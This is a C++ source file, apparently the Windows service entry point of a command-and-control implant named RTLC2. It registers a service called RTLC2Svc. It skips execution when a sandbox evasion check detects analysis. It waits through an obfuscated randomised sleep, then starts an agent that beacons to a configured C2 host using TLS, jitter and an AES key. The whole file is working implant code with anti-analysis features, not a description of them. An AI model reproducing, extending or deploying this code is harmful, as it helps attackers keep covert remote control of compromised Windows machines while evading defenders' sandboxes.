#ifdef _WIN32
#include <windows.h>
#include "config.h"
#include "agent.h"
#include "evasion.h"
#include <cstdlib>

static SERVICE_STATUS_HANDLE g_hServiceStatus = NULL;
static SERVICE_STATUS g_ServiceStatus = {};
static volatile LONG g_started = 0;

static void RunAgent() {
    if (InterlockedCompareExchange(&g_started, 1, 0) != 0)
        return;

#if RTLC2_SANDBOX_EVASION
    if (rtlc2::evasion::IsSandbox())
        return;
#endif

    rtlc2::AgentConfig config;
    config.c2_host        = RTLC2_C2_HOST;
    config.c2_port        = RTLC2_C2_PORT;
    config.use_tls        = RTLC2_USE_TLS;
    config.sleep_interval = RTLC2_SLEEP_SEC;
    config.jitter         = RTLC2_JITTER_PCT;
    config.aes_key        = RTLC2_AES_KEY_HEX;
    config.user_agent     = RTLC2_USER_AGENT;

#if RTLC2_DELAY_EXEC
    rtlc2::evasion::ObfuscatedSleep(5 + (std::rand() % 10), 0);
#endif

    rtlc2::Agent agent(config);
    agent.Run();
}

static DWORD WINAPI ServiceCtrlHandlerEx(DWORD dwControl, DWORD dwEventType,
                                          LPVOID lpEventData, LPVOID lpContext) {
    (void)dwEventType;
    (void)lpEventData;
    (void)lpContext;

    switch (dwControl) {
        case SERVICE_CONTROL_STOP:
        case SERVICE_CONTROL_SHUTDOWN:
            g_ServiceStatus.dwCurrentState = SERVICE_STOP_PENDING;
            SetServiceStatus(g_hServiceStatus, &g_ServiceStatus);
            g_ServiceStatus.dwCurrentState = SERVICE_STOPPED;
            g_ServiceStatus.dwWin32ExitCode = 0;
            SetServiceStatus(g_hServiceStatus, &g_ServiceStatus);
            return NO_ERROR;

        case SERVICE_CONTROL_INTERROGATE:
            SetServiceStatus(g_hServiceStatus, &g_ServiceStatus);
            return NO_ERROR;
    }
    return ERROR_CALL_NOT_IMPLEMENTED;
}

static VOID WINAPI SvcMain(DWORD dwArgc, LPWSTR* lpszArgv) {
    (void)dwArgc;
    (void)lpszArgv;

    g_hServiceStatus = RegisterServiceCtrlHandlerExW(
        L"RTLC2Svc", ServiceCtrlHandlerEx, NULL);
    if (!g_hServiceStatus)
        return;

    g_ServiceStatus.dwServiceType      = SERVICE_WIN32_OWN_PROCESS;
    g_ServiceStatus.dwCurrentState     = SERVICE_RUNNING;
    g_ServiceStatus.dwControlsAccepted = SERVICE_ACCEPT_STOP | SERVICE_ACCEPT_SHUTDOWN;
    g_ServiceStatus.dwWin32ExitCode    = 0;
    g_ServiceStatus.dwCheckPoint       = 0;
    g_ServiceStatus.dwWaitHint         = 0;
    SetServiceStatus(g_hServiceStatus, &g_ServiceStatus);

    // Run agent (blocks until agent exits)
    RunAgent();

    g_ServiceStatus.dwCurrentState  = SERVICE_STOPPED;
    g_ServiceStatus.dwWin32ExitCode = 0;
    SetServiceStatus(g_hServiceStatus, &g_ServiceStatus);
}

int main() {
    SERVICE_TABLE_ENTRYW svcTable[] = {
        { (LPWSTR)L"RTLC2Svc", SvcMain },
        { NULL, NULL }
    };

    // Try to connect to SCM - if it fails, we're running from command line
    if (!StartServiceCtrlDispatcherW(svcTable)) {
        DWORD err = GetLastError();
        if (err == ERROR_FAILED_SERVICE_CONTROLLER_CONNECT) {
            // Not running as service - run agent directly (debug/testing)
            RunAgent();
        }
    }

    return 0;
}

#endif // _WIN32
